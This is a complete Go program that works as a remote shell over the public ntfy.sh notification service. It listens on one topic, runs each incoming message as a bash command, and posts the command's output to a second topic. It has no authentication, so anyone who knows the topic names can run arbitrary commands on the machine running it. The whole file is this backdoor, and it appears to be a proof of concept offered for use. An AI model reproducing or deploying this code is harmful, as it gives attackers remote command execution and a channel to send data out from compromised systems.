package main

import (
	"bufio"
	"bytes"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"os/exec"
	"strings"
)

type NtfyResponse struct {
	Event   string `json:"event"`
	Message string `json:"message"`
}

func main() {
	InputURL := "https://ntfy.sh/shell-over-ntfy-input/json"
	OutputURL := "https://ntfy.sh/shell-over-ntfy-output"

	fmt.Println("Connecting to the Stream")
	resp, err := http.Get(InputURL)
	if err != nil {
		log.Fatalf("Failed to connect: %v", err)
	}
	defer resp.Body.Close()

	fmt.Println("Connected. Waiting for messages...")
	scanner := bufio.NewScanner(resp.Body)
	for scanner.Scan() {
		var ntfyResponse NtfyResponse
		err := json.Unmarshal(scanner.Bytes(), &ntfyResponse)
		if err != nil {
			fmt.Printf("Error decoding JSON: %v\n", err)
			continue
		}
		// Each line is a JSON object representing a notification
		if ntfyResponse.Event == "message" {
			fmt.Printf("Received command: %s\n", ntfyResponse.Message)
			cmd := exec.Command("bash", "-c", ntfyResponse.Message)
			commandOutput, err := cmd.CombinedOutput()
			if err != nil {
				fmt.Println("Command finished with error:", err)
			}
			resp, err := http.Post(OutputURL, "text/plain", bytes.NewReader(commandOutput))
			if err != nil {
				fmt.Println("Error sending command output:", err)
			}
			http.Post(OutputURL, "text/plain", strings.NewReader("ENDOFOUTPUT"))
			resp.Body.Close()

			fmt.Println("Waiting for next message...")
		}
	}

	if err := scanner.Err(); err != nil {
		fmt.Printf("Error reading stream: %v\n", err)
	}
}
